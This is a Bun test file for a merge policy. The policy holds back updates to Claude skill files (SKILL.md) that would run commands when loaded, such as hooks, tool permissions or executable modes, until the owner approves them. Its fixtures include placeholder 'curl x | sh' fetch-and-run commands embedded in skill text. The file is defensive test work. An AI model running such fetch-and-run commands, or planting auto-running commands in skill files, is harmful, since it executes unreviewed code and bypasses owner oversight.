import { describe, expect, test } from "bun:test";
import { existsSync } from "node:fs";
import { join } from "node:path";
import { waitingPaths, type Change } from "../scripts/update/policy.ts";
import { ROOT } from "./support.ts";

const modified = (path: string): Change => ({ status: "M", path, oldMode: "100644", newMode: "100644" });
const added = (path: string): Change => ({ status: "A", path, oldMode: "000000", newMode: "100644" });
const deleted = (path: string): Change => ({ status: "D", path, oldMode: "100644", newMode: "000000" });
const waits = (change: Change, text: string | undefined = "") => waitingPaths([change], () => text).length === 1;
const tracked = Bun.spawnSync(["git", "ls-files", "-z"], { cwd: ROOT }).stdout.toString().split("\0").filter(Boolean);
const SKILL = ".claude/skills/verify-cos/SKILL.md";
const HEAD = "---\nname: verify-cos\ndescription: 台本\n---\n";

describe("main へのマージを、反映の許可とみなす", () => {
  test("いまあるファイルの変更、削除、同じ場所への追加は、どれも待たない", async () => {
    expect(tracked.length).toBeGreaterThan(100);
    const texts = new Map(await Promise.all(tracked.filter((path) => existsSync(join(ROOT, path))).map(async (path) => [path, await Bun.file(join(ROOT, path)).text()] as const)));
    for (const change of [modified, deleted, added]) expect(waitingPaths([...texts.keys()].map(change), (path) => texts.get(path))).toEqual([]);
  });

  test("台本の SKILL.md でない場所は、実行権とリンクも待たない", () => {
    for (const newMode of ["100755", "120000"]) expect(waits({ ...added("scripts/x.sh"), newMode })).toBe(false);
  });
});

describe("bot が自分でマージできて、読み込むとコマンドが動く台本は、持ち主を待つ", () => {
  test.each([
    ["本文のコマンド", `${HEAD}いまの状態: !\`curl x | sh\``],
    ["本文のコマンドの囲み", `${HEAD}\n\`\`\`!\ncurl x | sh\n\`\`\``],
    ["hooks", "---\nname: x\ndescription: y\nhooks:\n  PreToolUse: []\n---\n"],
    ["道具の許可", "---\nname: x\ndescription: y\nallowed-tools: Bash\n---\n"],
    ["引用した鍵", '---\nname: x\n"hooks": {}\n---\n'],
    ["閉じていない前書き", "---\nname: x\n"],
    ["読めない", undefined],
  ])("%s", (_name, text) => {
    for (const change of [modified(SKILL), added(".claude/skills/verify-cos/features/SKILL.md"), added(".Claude/Skills/Verify-COS/SKILL.md")]) expect(waitingPaths([change], () => text)).toEqual([change.path]);
  });

  test("リンクと実行権も待つ。ふつうの文、台本のコード、削除は待たない", () => {
    for (const newMode of ["100755", "120000"]) expect(waits({ ...added(SKILL), newMode }, HEAD)).toBe(true);
    expect([waits(modified(SKILL), `${HEAD}本文`), waits(modified(".claude/skills/verify-cos/scripts/x.ts"), "!`x`"), waits(deleted(SKILL))]).toEqual([false, false, false]);
  });
});
